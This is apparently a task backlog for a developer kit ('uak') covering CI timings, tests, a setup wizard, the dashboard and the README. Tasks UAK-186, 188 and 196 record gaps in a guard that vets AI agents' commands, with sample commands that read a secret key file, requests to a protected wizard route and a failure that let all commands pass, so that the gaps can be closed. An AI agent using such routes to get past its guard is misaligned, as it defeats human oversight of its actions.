- **Acceptance:** `approval_check` reads `Review-Mode` from the base branch's configuration; `UAK_REVIEW_MODE` in the environment of `uak merge` cannot turn a project whose base says `gh` into one approved on claims. Why: the review of UAK-155 found the variable still read at `review-merge.sh:276`, so a task with a real pull request could be merged on a claims approval by whoever sets it, the tests that rely on the variable today set the mode in their fixture's base instead; the list of changed lines is in the task's note for the human's `uak allow`, the hint of `uak done` about `--pr none` no longer names the environment variable, a file or folder name with a newline is refused by the smoke boot with the same `SMOKE_REFUSED` line as the other names, and nothing runs
- **Tests:** env_review_mode_does_not_change_the_merge, merge_reads_the_base_mode, newline_name_is_refused_by_name
- **Verify:** `python3 kit/.uak/tests/test_done_without_github.py && python3 kit/.uak/tests/test_smoke_onboarding.py`
- **Next step:** `approval_check` in kit/.uak/bin/lib/review-merge.sh; `git grep -n UAK_REVIEW_MODE kit/.uak/tests` lists the tests to move to the base's configuration; changed assertions need `uak allow UAK-186 --tests` from the human
## UAK-187 · A test's seconds live in its own file, so two tasks that add a test can run at once

- **Type:** refactor
- **Priority:** P0
- **Estimate:** 3 h
- **Depends on:** UAK-156
- **Paths:** scripts/kit_lint.py, scripts/ci_select.py, kit/.uak/tests/timings, kit/.uak/tests/test_ci_shards.py, kit/.uak/tests/test_ci_tiers.py, kit/.uak/tests/test_ci_timings.py, kit/.uak/docs/WHY.md, AGENTS.md, install.sh, kit/.uak/tests/test_install_light.py
- **Acceptance:** the seconds of a test file are read from `kit/.uak/tests/timings/NAME.txt` (two lines: `ci N` and `windows N`, an optional `# why` line), one file per test; `CI_SECONDS` and `CI_WINDOWS_SECONDS` in `scripts/kit_lint.py` are built from that folder at import, with the same values as today for every test (a case compares the two tables before and after, entry by entry). Why: thirteen published tasks (UAK-156, 158 … 167, 169) list `scripts/kit_lint.py` only to add two numbers, the protocol refuses two live claims that share a path, so on 2026-11-23 the tasks of plan "visual setup" could only run one at a time, a task that adds a test adds its own timing file and does not touch `scripts/kit_lint.py`; AGENTS.md says so in one sentence, the lint still refuses a test file with no entry for either system and names the file to create; it also refuses a timing file with no test, a line it cannot read, a number that is not a whole number of seconds between 1 and 3600, and a second `ci` or `windows` line, `lint.CI_SECONDS`, `lint.CI_WINDOWS_SECONDS`, `ci_seconds`, `ci_windows_seconds`, `ci_shards` and `timing_problems` keep their names and results, so no existing case of `test_ci_shards` or `test_ci_tiers` changes; the shards of main are the same lists as before, the timing files are not installed in a project: an install has the same number of files as before this task, a pull request that changes only a timing file runs the first tier, not the whole matrix
- **Tests:** tables_equal_before_and_after, test_without_timing_file_is_named, timing_file_without_test_is_refused, unreadable_timing_line_is_refused, shards_are_unchanged, timings_are_not_installed, timing_only_change_is_first_tier
- **Verify:** `python3 kit/.uak/tests/test_ci_timings.py && python3 kit/.uak/tests/test_ci_shards.py && python3 kit/.uak/tests/test_ci_tiers.py && python3 scripts/kit_lint.py`
- **Next step:** `CI_SECONDS` at scripts/kit_lint.py:122 and `CI_WINDOWS_SECONDS` at :160; write the folder from the two tables with a script run once, then replace the literals by the reader. After it merges the human amends the Paths of the open tasks (remove `scripts/kit_lint.py`, add `kit/.uak/tests/timings`): the amend file is written with this task

## UAK-188 · The guard and SECURITY.md know the wizard's reopen key and its two new requests

- **Type:** fix
- **Priority:** P1
- **Estimate:** 2 h
- **Depends on:** UAK-156
- **Paths:** kit/.uak/bin/guard, kit/.uak/docs/SECURITY.md, kit/.uak/tests/test_setup_trust.py, kit/.uak/tests/test_guard_wizard_files.py, kit/.uak/tests/timings
- **Acceptance:** while a wizard is live for the project (its port file names a live process), the guard refuses an agent's command that reads, copies or prints `uak-wizard.key`, and one that names `/api/reopen` or `/api/closing` on the wizard's port or on a port it cannot read; with no live wizard the same commands pass, and a project's own `/api/reopen` on another port passes. Why: the review of UAK-156 ran `cat .git/uak-wizard.key` and a `curl` to `/api/reopen` through `guard check` and both were allowed; the key gives a fresh code for the human's page, the guard refuses an agent's command that removes or rewrites `uak-wizard.port`, `uak-wizard.key` or `uak-wizard.children` while a wizard is live: without the port file the rule above stops matching, SECURITY.md says what is left: a script that hides the request, any process of the same user that reads the key, and what the person sees when it happens (the line on the first server's terminal, the entry in the register, the notice on the open page); the sentence about a stolen code being "used once" is corrected for the reopen route, no rule of UAK-153's guard changes its result on the cases of `test_setup_trust`
- **Tests:** key_read_is_refused_while_live, reopen_and_closing_are_refused_on_the_wizard_port, same_names_pass_without_a_wizard, other_port_passes, record_files_cannot_be_removed_while_live, security_doc_names_the_reopen_key
- **Verify:** `python3 kit/.uak/tests/test_guard_wizard_files.py && python3 kit/.uak/tests/test_setup_trust.py`
- **Next step:** `wizard_mentioned` in kit/.uak/bin/guard; SECURITY.md line 42; the guard is the human's file, so the merge goes to the human

## UAK-189 · The gate's smoke does not inherit the caller's task, and three small leftovers of the reviews

- **Type:** fix
- **Priority:** P1
- **Estimate:** 3 h
- **Depends on:** UAK-186, UAK-185
- **Paths:** kit/.uak/bin/lib/review-merge.sh, kit/.uak/bin/lib/smoke-init.sh, kit/.uak/bin/hook, kit/.uak/tests/test_gate_environment.py, kit/.uak/tests/test_hook_session_start_speed.py, kit/.uak/tests/test_smoke_onboarding.py, kit/.uak/tests/timings
- **Acceptance:** `uak merge` run from a task's worktree gives the same smoke result as from the main checkout: the gate removes `UAK_TASK` (and the other variables `.uak-env` sets) from the environment of its smoke. Why: on 2026-11-23 the merge of UAK-157, run from its worktree, failed `test_manual_notes` and `test_task_participants` because their fixtures recorded under the real task; from the main checkout without the variable it merged, a pending black-box file whose owner belongs to another user of the system is not taken: a `kill -0` that fails for lack of permission counts as "alive" (the review of UAK-185: EPERM was read as "dead"), the smoke boot refuses a newline in any component of a path, not only in the last name, in `Review-Mode: auto` a project without `gh` in PATH says which mode it chose and why, once, in `uak done` and `uak merge`
- **Tests:** merge_from_worktree_equals_merge_from_main, smoke_environment_has_no_task, other_users_pending_file_is_left, newline_in_a_folder_is_refused, auto_mode_says_what_it_chose
- **Verify:** `python3 kit/.uak/tests/test_gate_environment.py && python3 kit/.uak/tests/test_smoke_onboarding.py && python3 kit/.uak/tests/test_hook_session_start_speed.py`
- **Next step:** where `approval_check` and the smoke are called in kit/.uak/bin/lib/review-merge.sh (search `smoke`); `bb_flush_job` in kit/.uak/bin/hook (search `kill -0`); the gate's library is the human's file, so the merge goes to the human
## UAK-190 · A killed black-box flush leaves no clone directory on Windows

- **Type:** fix
- **Priority:** P0
- **Estimate:** 3 h
- **Depends on:** UAK-189
- **Paths:** kit/.uak/bin/hook, kit/.uak/bin/bb, kit/.uak/tests/test_hook_session_start_speed.py, kit/.uak/tests/timings/test_hook_session_start_speed.txt
- **Acceptance:** after the hook kills a `bb flush` that passed its limit, no `uak-bb-tmp.*` directory is left in the git directory, on Windows as on Linux and macOS: the case `killed_bb_flush_is_recovered_and_published_once` passes 20 times in a row on a Windows runner. Why: on main at `967f794` (run 45326081765, `windows (10)`) the case failed with "the killed flush's clone directory is removed: […/.git/uak-bb-tmp.1795494673.16989]"; it had passed in the review of UAK-185 and in three earlier runs of main, so the removal races with the kill (a file still open in the killed tree cannot be removed on Windows), the removal is retried for a bounded time after the kill and, when it still fails, the next flush removes the leftover first; a leftover older than its limit is never read as a live clone, the cause is written in the test's comment with the measurement that showed it (how long after the kill the directory could be removed, on Windows), the file's Windows seconds are measured again and written with a `# measured` line; if it stays over 300 s, WHY.md says that a failure of this file on Windows is never retried in its job and needs `gh run rerun ID --failed`
- **Tests:** killed_flush_leaves_no_clone_on_windows, leftover_clone_is_removed_by_the_next_flush
- **Verify:** `python3 kit/.uak/tests/test_hook_session_start_speed.py`
- **Next step:** `bb_flush_job` and the kill of a limited job in kit/.uak/bin/hook; where `bb` makes `uak-bb-tmp.<time>.<pid>` through TMPDIR; prove it on CI with the label `ci-full` on the pull request, since the failure is only seen on Windows

## UAK-191 · CI leftovers: a cancelled step leaves no test running, and stale seconds are measured again

- **Type:** fix
- **Priority:** P2
- **Estimate:** 2 h
- **Depends on:** UAK-169
- **Paths:** scripts/ci_select.py, kit/.uak/tests/test_ci_tiers.py, kit/.uak/tests/timings/test_done_without_github.txt, kit/.uak/tests/timings/test_ci_tiers.txt, kit/.uak/tests/timings/test_install_choice.txt, kit/.uak/tests/timings/test_guard_wizard_files.txt
- **Acceptance:** when the driver of a test job receives SIGTERM or SIGINT (a cancelled step), the test file it is running and that file's children end with it: nothing is left reparented. Why: the review of UAK-169 sent SIGTERM to the driver and the test file and its grandchild kept running in their own session, `test_done_without_github` says `windows 68` and takes 187 to 263 s on Windows: its file, and the three others listed in Paths whose seconds were estimates, carry the median of the last five runs of main with a `# measured` line, no shard of main passes 80 % of its bound with the new numbers; if one does, the task says which and stops for the human (the number of jobs is the human's to change)
- **Tests:** cancelled_driver_leaves_no_test_running
- **Verify:** `python3 kit/.uak/tests/test_ci_tiers.py && python3 scripts/kit_lint.py`
- **Next step:** `run_files` and the session it starts each file in (scripts/ci_select.py); the group times in `gh run view RUN --log --job JOB` of the last five runs of main
## UAK-192 · The wizard runs the command for you: a button where today it shows a command to copy

- **Type:** feature
- **Priority:** P0
- **Estimate:** 8 h
- **Depends on:** UAK-159
- **Paths:** kit/.uak/bin/lib/setup.html, kit/.uak/bin/lib/setup.py, kit/.uak/bin/lib/workspace.js, kit/.uak/docs/SECURITY.md, kit/.uak/docs/CLI.md, kit/.uak/tests/test_setup_run_here.py, kit/.uak/tests/test_setup_language.py, kit/.uak/tests/timings/test_setup_run_here.txt
- **Acceptance:** every command the wizard shows in a copy box has a button that does it from the page, and the copy box stays beside it for who prefers the terminal. Why (the human, 2026-11-24, on the screens of UAK-159): "if it is meant to make the work easier, why does it make you run commands in an uncomfortable way? can't there be a button to run it from there?", "Start this agent" (the Start screen) opens a terminal window of the person's system in the project folder with the agent's command already running: Terminal on macOS, Windows Terminal or `cmd` on Windows, the first of `x-terminal-emulator`, `gnome-terminal`, `konsole`, `xterm` on Linux. The coding tool is interactive, so it runs in that window, never hidden inside the server. When no terminal can be opened (a remote machine, no display, WSL without one) the button says so in one sentence and the copy box is what remains; the page never says "started" for a window it could not open, the commands that are not interactive run in the server and show their progress next to the button, with the time, the last lines of output under "Technical details", and the result in a sentence: deploy help and the smoke that boots the app, adding an external skill, saving the live link, the readiness check, and the command the Rules screen gives to open `PROJECT.md` (it opens the file in the system's editor), the server runs only commands from a fixed list built by the server from the project's state; the page sends the name of an action and its fields, never a command line, and a field is validated like the forms of today (no shell, arguments as a list). A request with an unknown action or a command line is refused and written in the register, what the browser may not grant stays that way: the button never writes `Review-Mode`, `Review-Independence`, `Auto-Merge` or `Merge-Engine`, never approves a plan or registers a reviewer in a way the forms of today do not, and never runs with `UAK_HUMAN` set from the page. SECURITY.md lists which actions have a button, which open a terminal, and which stay copy-only with the reason, every process a button starts is in `uak-wizard.children` and ends with the wizard like the others (UAK-156), except the terminal windows, which are the person's: closing the wizard leaves them open, and the page says so, a running action can be stopped from the page; two clicks do not start it twice; an action that fails says what to do next to its button (the rule of UAK-159), Spanish and English for every new sentence; screenshots at 1280 and 390, light and dark, of the Start screen with one agent started and of one action running, one failed and one refused are in `.uak-shots/UAK-192/`
- **Tests:** every_copy_box_has_a_button, start_opens_a_terminal_or_says_why, no_terminal_falls_back_to_copy, page_cannot_send_a_command_line, unknown_action_is_refused_and_recorded, button_grants_no_authority, started_processes_end_with_the_wizard, double_click_starts_once, running_action_can_be_stopped
- **Verify:** `python3 kit/.uak/tests/test_setup_run_here.py && python3 kit/.uak/tests/test_setup_trust.py && python3 kit/.uak/tests/test_setup_processes.py`
- **Next step:** `run_command` and the child record in kit/.uak/bin/lib/setup.py (search `CHILD_RECORD`); the copy rows of the Start and Dashboard screens in setup.html; the terminal opener is a function with one branch per system, tested with a fake opener on PATH. The guard's files are not touched
## UAK-193 · An install never copies Python's bytecode, so the merge gate's smoke stops counting it

- **Type:** fix
- **Priority:** P0
- **Estimate:** 2 h
- **Depends on:** UAK-190
- **Paths:** install.sh, kit/.uak/tests/test_install_light.py, kit/.uak/tests/timings/test_install_light.txt
- **Acceptance:** an install made from a kit folder that holds `__pycache__` directories or `.pyc` files (in `bin`, `bin/lib`, `docs`, `modes`, `templates`, `settings`, `stacks` or a skill) writes none of them into the project, in every mode and for an update as for a first install. Why: on 2026-11-24 the gate's smoke for UAK-190 failed `marathon_install_under_260_files` twice with 270 and 271 files against a bound of 270, while the same case alone on main counts 256; `install.sh` copies `.uak/bin` and the other parts with `cp -R` and removes `__pycache__` only under `tests`, so the bytecode that the other test files of the smoke write into `kit/.uak/bin/lib` while they run is installed and counted. With two `.pyc` files planted the case counted 258, the count of `marathon_install_under_260_files` is the same alone and while the whole smoke runs in four shards: a case plants bytecode in the kit's folders before installing and the count does not move, an install does not delete or change anything in the kit's own folder (the source): bytecode is left out of the copy, not removed from where it was, a project's own `__pycache__` outside `.uak/` and the kit's folders is never touched by an install or an update
- **Tests:** install_copies_no_bytecode, update_copies_no_bytecode, count_is_the_same_with_bytecode_in_the_kit, source_folder_is_left_as_it_was
- **Verify:** `python3 kit/.uak/tests/test_install_light.py`
- **Next step:** the loop `for part in bin docs modes templates settings stacks` in install.sh (line 153) and the skill copies below it; `files()` in the test
## UAK-194 · The Share card can be saved on a phone

- **Type:** fix
- **Priority:** P0
- **Estimate:** 3 h
- **Depends on:** UAK-162
- **Paths:** kit/.uak/bin/lib/dash.html, kit/.uak/tests/test_dashboard_truth.py, docs/DASHBOARD.md
- **Acceptance:** on an iPhone, with the dashboard opened over plain `http://` from another machine or from a file, the person leaves the Share dialog with the image saved or shared: the dialog shows the card as a real image (an `<img>` whose source is the exported PNG, in both formats), so a long press offers "Save to Photos", "Copy" and "Share", and one sentence under it says so. Why: on 2026-11-25 the human could neither copy nor download the card on an iPhone; the dialog drew a `<canvas>` (a long press on a canvas offers nothing), "Copy image" needs the clipboard API, which browsers give only to `https://` or `localhost`, and "Download PNG" used a link with `download` on a blob, which Safari on iOS ignores from a page like that, where the browser can share a file (`navigator.canShare` with the PNG), a "Share" button hands the image to the system's sheet (Instagram, Photos, Messages); where it cannot, the button is not shown, "Copy image" and "Download PNG" are shown only where they work, decided by testing the capability and not the browser's name; a button that cannot work is not on the screen, and when none of the three can, the image and its sentence are what remains. No button fails in silence: a refusal says what to do instead, nothing of this needs a network request or a server; the image shown is byte for byte the PNG that would be downloaded, at 1200×630 and 1080×1920, the dialog fits a phone: at 390×844 the image, the format switch and the actions are visible without scrolling sideways, and the image is not shown smaller than half its width allows
- **Tests:** share_dialog_shows_a_real_image, share_buttons_follow_capability, share_refusal_says_what_to_do, share_image_equals_the_download
- **Verify:** `python3 kit/.uak/tests/test_dashboard_truth.py`
- **Next step:** the Share dialog in kit/.uak/bin/lib/dash.html (search `toBlob` and `clipboard`); the capability checks are pure functions over an object that stands for `navigator`, so the cases run under node without a browser, and in Chromium with a phone profile when Playwright is present
## UAK-195 · CI has a browser: the cases that need one run there, and a case that did not run says so

- **Type:** fix
- **Priority:** P0
- **Estimate:** 4 h
- **Depends on:** UAK-191
- **Paths:** .github/workflows/test.yml, scripts/ci_select.py, kit/.uak/tests/test_ci_browser.py, kit/.uak/tests/timings/test_ci_browser.txt, kit/.uak/docs/WHY.md, AGENTS.md
- **Acceptance:** the Linux suite jobs of the kit's CI install Chromium for Playwright (pinned version, cached between runs) before the tests, on pull requests and on main; the install's seconds are measured and written in WHY.md, and a pull request does not wait more than 60 s longer for it once the cache is warm. Why: on 2026-11-24 and 25 the reviews of UAK-159, UAK-162, UAK-192 and UAK-194 found defects that only a browser shows (a click refused in the first second after load, a tab that stopped drawing on partial data, a dialog that opened nothing); every case that needs Playwright passed in CI without running, so a green CI said nothing about them and each defect cost a review round, a test case that needs a browser and finds none does not print PASS: it prints `SKIP name (no browser)`, the file's result line counts skips, and on a job that declares it has a browser (an environment variable set by the workflow) a skip for lack of browser fails the file. On macOS and Windows, and on a developer's machine without Playwright, a skip stays a skip, the summary of a CI run says how many cases ran in a browser and how many were skipped, per system, the kit's rule is written once in AGENTS.md: behaviour of a page is tested in pure functions under node and in Chromium; a case that only reads the page's source does not count as testing a behaviour, nothing is downloaded at install time of the kit, and an installed project gains no file and no dependency: the browser is the kit's CI's, not the product's
- **Tests:** browser_cases_run_on_the_linux_job, skip_without_browser_is_not_a_pass, skip_fails_where_a_browser_is_declared, summary_counts_browser_cases, install_gains_no_file
- **Verify:** `python3 kit/.uak/tests/test_ci_browser.py && python3 kit/.uak/tests/test_ci_tiers.py && python3 scripts/kit_lint.py`
- **Next step:** how the existing cases find Playwright (search `playwright` in kit/.uak/tests: `test_setup_guide.py`, `test_setup_resume.py`, `test_dashboard_truth.py`, `test_setup_run_here.py`) and what they print when it is missing; the `suite` job in `.github/workflows/test.yml`; the workflow is the human's file, so the merge goes to the human. The helper that prints SKIP lives in each test file today: changing those files is not in this task's Paths, so this task adds the shared rule and the check of the result lines, and lists the files to convert for the tasks that own them
## UAK-196 · The wizard never kills a process it did not start, and the guard knows the wizard's new routes and files

- **Type:** fix
- **Priority:** P0
- **Estimate:** 4 h
- **Depends on:** UAK-192
- **Paths:** kit/.uak/bin/lib/setup.py, kit/.uak/bin/guard, kit/.uak/docs/SECURITY.md, kit/.uak/tests/test_setup_processes.py, kit/.uak/tests/test_guard_wizard_files.py, kit/.uak/tests/timings/test_setup_processes.txt, kit/.uak/tests/timings/test_guard_wizard_files.txt
- **Acceptance:** every kill the wizard does checks that the process is still the one it recorded: `stop_children()` compares each recorded pid with its recorded start time, as `reap_children` and `TreeWatch.kill` already do, and skips a pid whose start time differs or cannot be read. Why: the review of UAK-192 planted a record whose stamp differed and `stop_children()` killed an unrelated process; since UAK-192 the record also holds the descendants of each run, so a pid that exits and is given to another program during a run could be killed when the wizard ends. The human's rule since the first day of this plan: the wizard must not ruin ports or processes, a case fails when the start-time check is removed from any of the three places (`stop_children`, `reap_children`, `TreeWatch.kill`): today removing it from `TreeWatch.kill` leaves the suite green, the sweep of launcher folders removes only folders this wizard created: the record line carries what proves it (the folder's device, inode and creation stamp, or a random name kept in the wizard's memory and its key file), and an empty `uak-agent-*` folder that a hand-written record names is left alone, while a wizard is live for the project, the guard refuses an agent's command that names `/api/run`, `/api/run/stop` or `/api/close` on the wizard's port or on a port it cannot read, and one that removes, empties or rewrites `uak-wizard.refused` or `uak-wizard.launchers`; with no live wizard the same commands pass, and the rules of UAK-188 keep their results on the cases of `test_guard_wizard_files` and `test_setup_trust`. Why: the reviews of UAK-159 and UAK-192 found the three routes missing from the guard's list (not exploitable: without the token the server answers 403) and that an agent could quietly delete the record of refused requests, an error of the `awk` the guard runs for the wizard's rules blocks the command and says so, instead of allowing it: today `WZ=$(awk …)` followed by `[ -z "$WZ" ] || block` lets every command through when `awk` fails (found by the author of UAK-188 when a duplicated function name made every refusal pass). A case runs the guard with an `awk` that exits non-zero, `uak-wizard.refused` cannot grow without bound: it keeps its last 200 lines, SECURITY.md lists the routes and the files as they are after this task, and what is still not covered on macOS (a descendant that started its own session and whose parent ended within the first poll), no foreground process is added to an unrelated command checked by the guard (counted as in UAK-188), and the wizard's idle CPU does not grow
- **Tests:** stop_children_checks_the_start_time, start_time_check_is_pinned_in_three_places, sweep_removes_only_its_own_folders, guard_refuses_the_new_routes_while_live, guard_protects_the_refused_and_launcher_records, awk_error_blocks, refused_record_is_bounded
- **Verify:** `python3 kit/.uak/tests/test_setup_processes.py && python3 kit/.uak/tests/test_guard_wizard_files.py && python3 kit/.uak/tests/test_setup_trust.py`
- **Next step:** `stop_children`, `reap_children`, `TreeWatch` and the launcher sweep in kit/.uak/bin/lib/setup.py; the wizard's endpoint regex in kit/.uak/bin/guard (line 716 at UAK-192) and `WZ=$(awk` (lines 133 and 346 at UAK-188); the guard is the human's file, so the merge goes to the human
## UAK-197 · The tests that fail now and then are fixed one by one, and a timing entry has room for a slow runner

- **Type:** fix
- **Priority:** P0
- **Estimate:** 10 h
- **Depends on:** UAK-195
- **Paths:** kit/.uak/tests/test_hook_session_start_speed.py, kit/.uak/tests/test_hook_session_start_locks.py, kit/.uak/tests/test_setup_branches.py, kit/.uak/tests/test_hook_claims.py, kit/.uak/tests/test_deploy_python_stdlib.py, kit/.uak/tests/test_dashboard_journey.py, kit/.uak/tests/test_ci_flaky.py, kit/.uak/tests/timings/test_hook_session_start_speed.txt, kit/.uak/tests/timings/test_hook_session_start_locks.txt, kit/.uak/tests/timings/test_setup_branches.txt, kit/.uak/tests/timings/test_hook_claims.txt, kit/.uak/tests/timings/test_deploy_python_stdlib.txt, kit/.uak/tests/timings/test_dashboard_journey.txt, kit/.uak/tests/timings/test_ci_flaky.txt, scripts/kit_lint.py, scripts/ci_timings.py, kit/.uak/tests/test_ci_shards.py, kit/.uak/tests/test_ci_tiers.py, kit/.uak/tests/test_ci_timings.py
- **Acceptance:** each test on this list passes 20 runs in a row on the system where it failed (a loop run in CI on that system, opt-in, its result in the pull request), and the cause of each is written in the test's comment with the run that showed it; a cause that cannot be found is said plainly with what was tried, as UAK-190 did. Why: on 2026-11-24 and 25 almost every task lost one or two CI rounds of 30 to 60 minutes to a failure it did not cause. The list, with a run of each: `test_deploy_python_stdlib deploy_recognises_stdlib_python` on macOS ("Address already in use" on the port the test picked, run 45645537660); `test_setup_branches install_refuses_a_non_base_branch` timing out twice on Windows (main at aaa61b01); `test_hook_claims fresh_reads_a_crlf_epoch` on Linux (pull request #71); `test_dashboard_journey` passing only on its second run on Windows (run 45635485890); in `test_hook_session_start_speed`: `stale_lock_reclaim_runs_once` (the gate's smoke of UAK-191, "ran pace 1 and map build 0 times"), and the Windows step that died with exit code 3840 and no FAIL line while the file ran (run 45645537660, job 139315504846), `test_hook_session_start_speed` is split so that no file of the kit takes more than 300 s on Windows: today it is 536 s there, so a failure of it is never retried in its job and costs a manual re-run of main. The cases about locks and simultaneous starts move to `test_hook_session_start_locks.py` unchanged (moved, not rewritten: the same assertions, the lint's "tests only grow" counts a moved case as kept), and both files carry measured timings, a test that needs a free port takes it without a race: it binds port 0 and passes the socket or the port it was given, or retries on "address in use" with another port; a helper does it once and the cases that pick a port by hand use it, a test's fixed sleep that waits for a process, a file or a lock is replaced by a wait on that condition with a bound, in the files of this task, a timing entry has room for a slow runner: an entry is the maximum measured over the runs read, per system it stands for, times 1.25, rounded up, and never less than the maximum plus 2 s; `scripts/ci_timings.py` reads the last N green runs of main with `gh`, prints for every test file the measured maximum per system and the entry the rule gives, and with `--write` rewrites the timing files it is told to, each with its `# measured DATE RUN` line. Why: with "maximum plus 1 s" a test that takes 25 to 96 s on macOS from run to run (UAK-192) forced five pushes of nothing but a number; public issue #85 lists nine files below their measurement, the Windows matrix has a twelfth shard when the longest shard passes 80 % of its bound: with today's table 11 shards put the longest at 1445 of 1800 s (80.3 %) and 12 put it at about 1326 s; the whole matrix is then 21 jobs, inside the cap of 22. The lint says which shard is the longest and its share, `test_ci_flaky.py` keeps the list of known intermittent cases in one place with, for each, the run that showed it and the task or issue that owns it; a case fixed here leaves the list, and the list is what the kit's documents and the briefs of agents cite, not in this task, listed in the pull request for their owners because the files belong to live tasks: `test_setup_language git_failures_are_plain` (Windows timeout), the dashboard server cases `live_url_link_is_shown_when_set` and `blocked_tasks_are_not_available` (Windows timeouts), `killed_bb_flush_is_recovered_and_published_once` (public issue #83)
- **Tests:** deploy_test_takes_its_port_without_a_race, no_file_takes_more_than_300_s_on_windows, moved_cases_are_the_same_cases, timing_rule_has_room_for_a_slow_runner, ci_timings_reads_runs_and_writes_entries, twelfth_shard_when_the_longest_passes_80, known_intermittent_list_names_its_runs
- **Verify:** `python3 kit/.uak/tests/test_ci_flaky.py && python3 kit/.uak/tests/test_ci_shards.py && python3 kit/.uak/tests/test_ci_tiers.py && python3 kit/.uak/tests/test_ci_timings.py && python3 scripts/kit_lint.py`
- **Next step:** read the failing runs' logs first (`gh run view RUN --log --job JOB`); `WINDOWS_MARGIN` and the shard count in scripts/kit_lint.py; the port choice in kit/.uak/tests/test_deploy_python_stdlib.py; the cases to move are the ones whose name has `lock`, `stale`, `eight_starts`, `storm` or `second_start` in kit/.uak/tests/test_hook_session_start_speed.py. Changed lines of existing tests need `uak allow UAK-197 --tests` from the human: the moved cases and the three cases of the shard count
## UAK-198 · The dashboard uses the whole screen on a wide monitor

- **Type:** fix
- **Priority:** P0
- **Estimate:** 4 h
- **Depends on:** UAK-165
- **Paths:** kit/.uak/bin/lib/dash.html, kit/.uak/tests/test_dashboard_layout.py, kit/.uak/tests/timings/test_dashboard_layout.txt, docs/DASHBOARD.md, docs/design/DIRECTION.md
- **Acceptance:** on a window 1440, 1920 and 2560 px wide, every tab of the dashboard uses the width: the content's right edge is within 32 px of the window's right edge, and no tab leaves an empty band at the right. Why: on 2026-11-25 the human opened the dashboard on a desktop monitor and found "a giant empty space at the right"; `.page` and `.wide` stop at 1360 px and are aligned to the left, so at 1920 px the content ends at 1432 px and 488 px are blank. Every screenshot of UAK-162 and UAK-165 was taken at 1280 and 390 px, where it does not show, the extra width is used, not stretched: on the summary the side column grows and, from 1600 px, its blocks sit in two columns (or a third column holds them), the squares of all tasks use the row, the board's columns share the width, and tables and lists get more columns or wider ones; a line of running text is never longer than about 90 characters, and a block does not become a wide empty box with a few words in it, the arrangement of UAK-165 still means the same at every width: a viewer's main and side lists are kept, and how many columns the side shows is the page's decision from the width, not something saved, nothing changes at 1280 px and below: the screens the human approved (1280, 390) are pixel for pixel the same, compared by the test on the layout's box sizes, from 320 to 3840 px wide no tab scrolls sideways, and the header's controls stay at the right edge of the window, `docs/design/DIRECTION.md` says the widths every screen is shot at from now on: 390, 1280 and 1920; the task's own screenshots are at those three, light and dark, of every tab
- **Tests:** content_reaches_the_right_edge_on_wide_screens, wide_screens_add_columns_not_stretch, layout_is_unchanged_at_1280_and_below, no_sideways_scroll_from_320_to_3840
- **Verify:** `python3 kit/.uak/tests/test_dashboard_layout.py`
- **Next step:** `.page` and `.wide` in kit/.uak/bin/lib/dash.html (`max-width: 1360px`, line 224 at UAK-165) and the media queries at 1100, 900 and 640 px; the cases measure boxes in Chromium at each width (CI's Linux jobs have a browser since UAK-195) and print `SKIP name (no browser)` where there is none
## UAK-199 · The tutorial's poster and video are drawn in the kit's direction

- **Type:** fix
- **Priority:** P1
- **Estimate:** 4 h
- **Depends on:** UAK-158
- **Paths:** docs/video/, kit/.uak/media/, kit/.uak/tests/test_setup_tutorial.py, kit/.uak/tests/timings/test_setup_tutorial.txt
- **Acceptance:** the tutorial's poster (`kit/.uak/media/tutorial-poster.jpg`) and every scene of the video (`tutorial.mp4`) use the kit's direction (`docs/design/DIRECTION.md`): the Lavanda palette in light, Inter for text and JetBrains Mono for commands, the radii and the window of the mock, no glow, no gradient, no purple card on a dark ground. Why: UAK-158 asked for it ("the tutorial's poster and its frames use the kit's palette") and it was not done because rendering needs Node and ffmpeg, which the author did not have; the review of UAK-158 found the poster still showing "the old dark-purple glow card", and the human decided on 2026-11-25 to do it in the team instead of leaving it to a contributor, the scenes show the wizard and the dashboard as they are now (the ten screens of UAK-159 with the line of nodes, the buttons of UAK-192, the dashboard of UAK-162 and UAK-165), not the screens of v6.8; what the video says still matches what the product does, step by step, and the captions in Spanish and English (`tutorial-es.vtt`, `tutorial-en.vtt`) match the new scenes to the second, the video is rendered by `npm run render` in `docs/video` from `scenes.html`, with the fonts the kit ships (no network request while rendering), and `docs/video/README.md` says how to render it and what it needs; the same command on another machine gives the same frames, the files are not heavier than today (video 820,642 bytes, poster 38,328 bytes) and the video is not longer than 75 seconds, a test reads the poster's pixels and three frames of the video and fails when the dominant colours are not the palette's (so the old card cannot come back), without needing ffmpeg at test time: the three frames are extracted when the video is rendered and committed beside it as small images the test compares with the poster's palette
- **Tests:** poster_uses_the_kit_palette, frames_use_the_kit_palette, captions_match_the_scenes, media_is_not_heavier
- **Verify:** `python3 kit/.uak/tests/test_setup_tutorial.py`
- **Next step:** `docs/video/scenes.html` and `render.mjs`; `cd docs/video && npm ci && npx playwright-core install chromium-headless-shell && npm run render`; ffmpeg must be on PATH (`sudo apt install -y ffmpeg` on the machine that renders). Screenshots of the poster and of each scene go to the human before review

## UAK-202 · The README is rewritten: what the kit is, in plain words, readable by a person and by an agent

- **Type:** docs
- **Priority:** P0
- **Estimate:** 6 h
- **Depends on:** UAK-195
- **Paths:** README.md, llms.txt, docs/GUIDE.md, docs/REFERENCE.md, docs/EVIDENCE.md, kit/.uak/tests/test_readme.py, kit/.uak/tests/timings/test_readme.txt
- **Acceptance:** the README is rewritten from an empty page, not edited: at most 150 lines, and its first screen answers four questions in this order with no slogan before them: what this is (one sentence a person outside the project understands), who it is for, what you get after ten minutes, and the one command to start. Why: the human, 2026-11-25: "every time it fills with more slop and buzzwords and it is not understandable for an agent"; the README is 656 lines and 57,919 bytes, with 26 top-level sections, and each release appended a section instead of rewriting, no sentence sells: no superlative, no "without chaos", "battle-tested", "blazing", "seamless", "powerful", "supercharge", "next-level" or the like; a list of such words lives in the test and a new one fails it. Every number in the README names what was measured and links to where (`docs/EVIDENCE.md`, a run, a task); a number that cannot be traced is removed, not softened, an agent can act from it: the commands are in code blocks that can be pasted as they are; every `uak` command the README names exists in `kit/.uak/bin/lib/commands.tsv` with the options shown (a case checks each one); a short section "For an agent reading this" says which file to read for what (`AGENTS.md` for the rules, `kit/.uak/docs/CLI.md` for commands, `kit/.uak/docs/WHY.md` for the reasons), and `llms.txt` says the same things in the same order, shorter, with no claim the README does not make, what leaves the README is not lost: the walkthroughs go to `docs/GUIDE.md`, the lists of commands, modes, stacks and options to `docs/REFERENCE.md`, the measurements and the team runs to `docs/EVIDENCE.md`; each is linked once from the README, and a case fails when a section of today's README has no home in one of the four files (by its heading or an explicit "dropped: reason" line in the pull request), the screenshots in the README are the product of today 